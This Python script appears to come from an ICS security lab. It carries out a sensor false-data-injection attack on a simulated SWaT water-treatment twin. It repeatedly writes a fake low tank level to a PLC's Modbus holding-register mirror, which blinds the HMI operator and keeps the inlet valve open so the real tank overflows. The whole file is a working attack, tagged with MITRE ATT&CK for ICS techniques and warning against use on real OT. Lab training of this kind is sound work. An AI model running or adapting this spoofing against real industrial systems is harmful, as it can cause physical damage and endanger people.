#!/usr/bin/env python3
# -----------------------------------------------------------------------------
# IoT-SimLab security lab -- Attack 2: Sensor False Data Injection (spoofing)
#
# MITRE ATT&CK for ICS:
#   T0856 Spoof Reporting Message
#   T0832 Manipulation of View
#   T0831 Manipulation of Control  (the spoofed level also drives PLC1 logic)
#
# Run ONLY from the PCN-only `attacker` container against the SWaT twin you run
# yourself. Never against real OT.
# -----------------------------------------------------------------------------
"""Attack 2 -- spoof the LIT-101 level sensor via its holding-register mirror.

Idea
----
Continuous sensors are read as input registers (FC04), but the register map
also mirrors each float32 sensor at holding registers 100+ "for fault
injection". We write a fake value there (FC16), low word first.

Target LIT-101 (PLC1, mirror register 100/101). Pinning it to a low value
(e.g. 300 mm) has two effects, the classic SWaT sensor-spoofing attack:

  * Manipulation of View  -- the HMI/Historian report a low, "safe" level, so
    the operator does not see a filling or overflowing tank.
  * Manipulation of Control -- PLC1's hysteresis opens MV-101 whenever
    LIT-101 <= L (500 mm), so the spoof keeps the inlet valve open and the real
    tank keeps filling.

Run together with Attack 1 for a coordinated "overflow while blind" scenario.
The spoof competes with the 1 Hz physics engine, so we rewrite at high rate.

Usage (inside the attacker container, in /app/security-lab/attacks)
-------------------------------------------------------------------
    python3 attack2_sensor_fdi.py --duration 120            # spoof LIT-101 = 300 mm
    python3 attack2_sensor_fdi.py --value 250 --duration 120
    # coordinated (two shells): attack1 in one, attack2 in the other
"""

from __future__ import annotations

import argparse
import time

import swat_modbus as mb

PLC1 = "192.168.1.10"
PORT = 502
LIT101_MIRROR = 100       # holding-register mirror of LIT-101 (float32, 100/101)
LIT101_INPUT = 100        # input register of LIT-101


def spoof(host: str, port: int, mirror: int, value: float,
          interval: float, duration: float) -> int:
    writes = 0
    deadline = time.time() + duration
    while time.time() < deadline:
        try:
            mb.write_sensor_mirror(host, port, mirror, value)
            writes += 1
        except mb.ModbusError as exc:
            print(f"[!] write rejected by target: exception code {exc.code}")
        except OSError as exc:
            print(f"[!] cannot reach {host}:{port}: {exc}")
            return writes
        time.sleep(interval)
    return writes


def main() -> None:
    p = argparse.ArgumentParser(description="Attack 2: sensor false data injection (LIT-101 spoof).")
    p.add_argument("--host", default=PLC1, help="target PLC IP (default: %(default)s = PLC1)")
    p.add_argument("--port", type=int, default=PORT)
    p.add_argument("--mirror", type=int, default=LIT101_MIRROR,
                   help="holding-register mirror address of the sensor (default: %(default)s = LIT-101)")
    p.add_argument("--value", type=float, default=300.0,
                   help="fake sensor value to report (default: %(default)s mm)")
    p.add_argument("--duration", type=float, default=120.0)
    p.add_argument("--interval", type=float, default=0.2, help="seconds between spoof writes")
    p.add_argument("--restore", action="store_true",
                   help="stop and let the physics engine retake the value")
    args = p.parse_args()

    print("=" * 70)
    print(" Attack 2 -- Sensor False Data Injection (MITRE T0856 / T0832)")
    print("=" * 70)
    print(f"[*] Target        : {args.host}:{args.port}, mirror register {args.mirror}")
    print(f"[*] Technique     : high-rate FC16 write of a fake float32 to the sensor mirror")
    print(f"[*] Spoofed value : {args.value:.1f}  (real value hidden from the operator)")
    print(f"[*] Expected impact: dashboard shows the fake level; PLC1 keeps MV-101 open")

    try:
        real = mb.read_sensor(args.host, args.port, LIT101_INPUT)
        print(f"[*] LIT-101 real (before): {real:.1f} mm")
    except OSError as exc:
        print(f"[!] could not reach the PLC ({exc}). Is the lab up? On pcn_net?")
        return

    print(f"[*] Spoofing for {args.duration:.0f}s (every {args.interval:.2f}s). "
          f"Compare the dashboard value to the real tank behaviour.")
    writes = spoof(args.host, args.port, args.mirror, args.value, args.interval, args.duration)
    print(f"[+] Sent {writes} accepted spoof writes.")
    if args.restore:
        print("[*] Stopped; the 1 Hz physics engine will overwrite the mirror on its next tick.")


if __name__ == "__main__":
    main()
